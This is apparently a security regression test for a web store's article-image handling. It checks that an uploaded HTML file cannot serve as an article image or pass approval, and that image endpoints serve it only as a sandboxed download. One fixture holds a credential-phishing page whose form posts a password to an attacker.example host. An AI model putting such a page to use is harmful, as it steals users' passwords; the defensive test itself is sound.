import assert from 'node:assert/strict';
import {randomBytes} from 'node:crypto';
import {readFileSync,readdirSync,realpathSync} from 'node:fs';
import {createRequire} from 'node:module';
// Security audit 01.12.2026 (fingerprint app/api/route:article-image-id-unchecked-type:text-html-inline).
// An uploaded text/html file must never become an article's main/secondary image, must not pass an approval straight
// from "review", and every image endpoint must serve a non-image as a download (never as a page on the store origin).
// Needs `npm run build` first.
const require=createRequire(realpathSync('node_modules/wrangler')+'/package.json'),{Miniflare}=require('miniflare');
const mf=new Miniflare({modules:[{type:'ESModule',path:'dist/server/index.js'},...readdirSync('dist/server',{recursive:true}).filter(p=>/\.(m?js)$/.test(p)&&p!=='index.js').map(p=>({type:'ESModule',path:'dist/server/'+p}))],compatibilityDate:'2026-05-15',compatibilityFlags:['nodejs_compat'],d1Databases:['DB'],r2Buckets:['BUCKET'],bindings:{SETTINGS_ENCRYPTION_KEY:randomBytes(32).toString('base64'),POSTFLOW_OWNER_EMAIL:'owner@example.test'},assets:{directory:'dist/client',binding:'ASSETS',routerConfig:{has_user_worker:true,invoke_user_worker_ahead_of_assets:true}},cf:false,outboundService:async()=>new Response('{}',{status:200})});
const headers=user=>({'oai-authenticated-user-id':user,'oai-authenticated-user-email':user+'@example.test'});
async function api(path,{user='client',method='GET',body,status=200}={}){const r=await mf.dispatchFetch('https://postflow.test/api/'+path,{method,headers:{...headers(user),'Content-Type':'application/json'},body:body===undefined?undefined:JSON.stringify(body)});const text=await r.text();assert.equal(r.status,status,method+' '+path+' '+text.slice(0,300));return {r,text,out:(r.headers.get('content-type')||'').includes('json')?JSON.parse(text):null};}
async function upload(name,type,bytes){const form=new FormData();form.set('file',new File([bytes],name,{type}));const multipart=new Request('https://postflow.test/api/files',{method:'POST',body:form});const r=await mf.dispatchFetch('https://postflow.test/api/files',{method:'POST',headers:{...headers('client'),'Content-Type':multipart.headers.get('Content-Type')},body:await multipart.arrayBuffer()});const text=await r.text();assert(r.ok,'upload '+name+' '+r.status+' '+text);return JSON.parse(text).file?.id||JSON.parse(text).id;}
const page='<!doctype html><title>Session expired</title><form action="https://attacker.example/steal" method=post><input name=password></form>';
const png=Buffer.from('89504e470d0a1a0a0000000d4948445200000001000000010806000000','hex');
try{
 const db=await mf.getD1Database('DB');for(const migration of readdirSync('drizzle').filter(f=>f.endsWith('.sql')).sort())for(const part of readFileSync('drizzle/'+migration,'utf8').split('--> statement-breakpoint').map(x=>x.trim()).filter(Boolean))await db.prepare(part).run();
 for(const user of ['owner','client'])await api('me',{user});
 const stamp=new Date().toISOString();
 await db.prepare("INSERT INTO websites(id,name,url,category,price,dr,active,data,updated) VALUES ('site-1','Site','https://site.example.test','general',10000,40,1,'{}',?)").bind(stamp).run();
 await db.prepare("INSERT INTO orders(id,user_id,number,status,subtotal,discount,vat,total,payment,paid,data,idempotency,created,updated) VALUES ('order-1','client','#1001','paid',10000,0,1800,11800,'invoice',1,'{\"vat_percent\":18}','order-1-fixture',?,?)").bind(stamp,stamp).run();
 await db.prepare("INSERT INTO articles(id,order_id,user_id,website_id,status,title,content,data,updated) VALUES ('art-1','order-1','client','site-1','review','Title','<p>Body text</p>','{}',?)").bind(stamp).run();
 const htmlId=await upload('page.html','text/html',page),pngId=await upload('photo.png','image/png',png);
 assert(htmlId&&pngId,'both files uploaded (text/html is still allowed as a plain file)');
 const version=async()=>Number((await db.prepare("SELECT version FROM articles WHERE id='art-1'").first()).version);
 // 1. saving the article with the HTML file as main or secondary image is refused
 for(const key of ['image_id','secondary_image_id']){
  const body={version:await version(),title:'Title',content:'<p>Body text</p>',content_format:'html',[key]:htmlId,[key==='image_id'?'image_credit':'secondary_image_credit']:'me'};
  const {text}=await api('articles/art-1',{method:'PATCH',body,status:400});assert(text.includes('קובץ תמונה תקין'),key+' refused with a clear message');
 }
 // a real picture is still accepted, and the article stays in review
 await api('articles/art-1',{method:'PATCH',body:{version:await version(),title:'Title',content:'<p>Body text</p>',content_format:'html',image_id:pngId,image_credit:'me'}});
 assert.equal((await db.prepare("SELECT status FROM articles WHERE id='art-1'").first()).status,'review');
 // 2. an HTML file put on the article some other way (old data) cannot be approved straight from "review"
 await db.prepare("UPDATE articles SET data=json_set(data,'$.image_id',?) WHERE id='art-1'").bind(htmlId).run();
 const refused=await api('articles/art-1/status',{user:'owner',method:'POST',body:{status:'approved',version:await version()},status:422});
 assert(refused.text.includes('אינה קובץ תמונה תקין'));
 assert.equal((await db.prepare("SELECT status FROM articles WHERE id='art-1'").first()).status,'review','not approved');
 // 3. every image endpoint serves the HTML file as a download, never as a page
 await db.prepare("UPDATE articles SET data=json_set(data,'$.image_id',?) WHERE id='art-1'").bind(pngId).run();
 await api('articles/art-1/status',{user:'owner',method:'POST',body:{status:'approved',version:await version()}});
 const job=await db.prepare("SELECT id FROM jobs WHERE id='publication:art-1'").first();assert(job,'dispatched to the supplier inbox');
 const fetchAs=async path=>{const r=await mf.dispatchFetch('https://postflow.test/api/'+path,{headers:headers('owner')});await r.arrayBuffer();return r;};
 const inboxPng=await fetchAs('supplier-inbox/publication:art-1?image=1');
 assert.equal(inboxPng.status,200);assert.equal(inboxPng.headers.get('content-type'),'image/png');assert.equal(inboxPng.headers.get('content-disposition'),'inline','a real picture still shows inline');
 await db.prepare("UPDATE articles SET data=json_set(data,'$.image_id',?) WHERE id='art-1'").bind(htmlId).run();
 const inboxHtml=await fetchAs('supplier-inbox/publication:art-1?image=1');
 assert.equal(inboxHtml.headers.get('content-disposition'),'attachment','HTML as an image is a download');
 assert.equal(inboxHtml.headers.get('content-type'),'application/octet-stream','never served as text/html');
 assert(inboxHtml.headers.get('content-security-policy').includes('sandbox'));
 // the supplier's own link (/api/supplier/<token>?asset=image) uses the same rule
 const raw=randomBytes(24).toString('hex'),hash=Buffer.from(await crypto.subtle.digest('SHA-256',new TextEncoder().encode(raw))).toString('hex');
 await db.prepare("INSERT INTO tokens(id,hash,kind,user_id,resource,expires,used) VALUES ('tok-fixture',?,'supplier','owner','art-1',?,0)").bind(hash,new Date(Date.now()+86400000).toISOString()).run();
 const viaToken=await fetchAs('supplier/'+raw+'?asset=image');
 assert.equal(viaToken.status,200);assert.equal(viaToken.headers.get('content-disposition'),'attachment');assert.equal(viaToken.headers.get('content-type'),'application/octet-stream');
 await db.prepare("UPDATE articles SET data=json_set(data,'$.image_id',?) WHERE id='art-1'").bind(pngId).run();
 const tokenPng=await fetchAs('supplier/'+raw+'?asset=image');assert.equal(tokenPng.headers.get('content-type'),'image/png');assert.equal(tokenPng.headers.get('content-disposition'),'inline');
 console.log('article-image-type: ok (save refused, approval refused, supplier-inbox and supplier link serve HTML as a download, real pictures still inline)');
}finally{await mf.dispose();}
